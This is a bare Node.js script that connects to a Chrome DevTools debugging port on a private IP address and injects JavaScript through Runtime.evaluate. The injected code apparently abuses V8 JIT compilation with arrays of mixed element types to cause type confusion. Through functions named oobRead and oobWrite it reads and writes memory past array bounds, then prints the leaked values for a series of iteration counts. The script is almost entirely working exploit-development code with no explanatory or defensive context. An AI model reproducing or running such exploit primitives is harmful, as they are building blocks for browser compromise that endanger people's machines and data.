const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={}){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));setTimeout(()=>{if(pending.has(mid)){pending.delete(mid);rej(new Error('timeout'));}},60000);});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
const Ns=process.argv.slice(2).map(Number);
const expr=`(()=>{
var out=[];
var Ns=${JSON.stringify(Ns)};
Ns.forEach(function(N, id){
  var gx='gx'+id;
  globalThis[gx]=null;
  var foo=new Function('y', gx+' = y;');
  var oobRead=new Function('return ['+gx+'[20],'+gx+'[24]];');
  var oobWrite=new Function('a', gx+'[24] = a;');
  var arr0=new Array(10); arr0.fill(1); arr0.a=1;
  var arr1=new Array(10); arr1.fill(2); arr1.a=1;
  var arr2=new Array(10); arr2.fill(3); arr2.a=1;
  globalThis[gx]=arr0;
  var arr=new Array(30); arr.fill(4); arr.a=1;
  var b=new Array(1); b.fill(1);
  var writeArr=[1.1];
  for (let i=0;i<N;i++){ if(i==N-2) arr2[0]=1.1; foo(arr1); }
  globalThis[gx][0]=1.1;
  for (let i=0;i<20000;i++){ oobRead(); }
  for (let i=0;i<20000;i++) oobWrite(1.1);
  foo(arr);
  var r=oobRead();
  out.push(N+':'+String(r[0])+','+String(r[1]));
});
return out.join(' | ');
})()`;
const r=await send('Runtime.evaluate',{expression:expr,returnByValue:true});
console.log(r.result&&r.result.value);
ws.close();process.exit(0);
